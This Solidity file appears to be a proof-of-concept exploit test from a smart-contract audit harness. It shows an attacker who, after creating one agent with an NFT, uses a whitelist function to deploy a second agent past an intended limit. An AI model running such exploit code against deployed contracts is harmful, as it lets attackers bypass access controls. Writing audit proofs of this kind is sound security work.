// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L03_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = address(0xB0B);
        _attacker(attacker);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.addWhitelistAddress(attacker);

        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 p2 = bytes32(uint256(0x1002));
        string memory prop = "proposal";
        string memory url = "https://example.com";

        vm.prank(attacker);
        blueprint.createAgentWithNFT(p1, prop, address(0), url, 1);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            p2,
            prop,
            address(0),
            url,
            2
        );

        bool ok = _bypass("whitelistedSecondAgentAfterNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), 2, "expected two agents");
    }
}
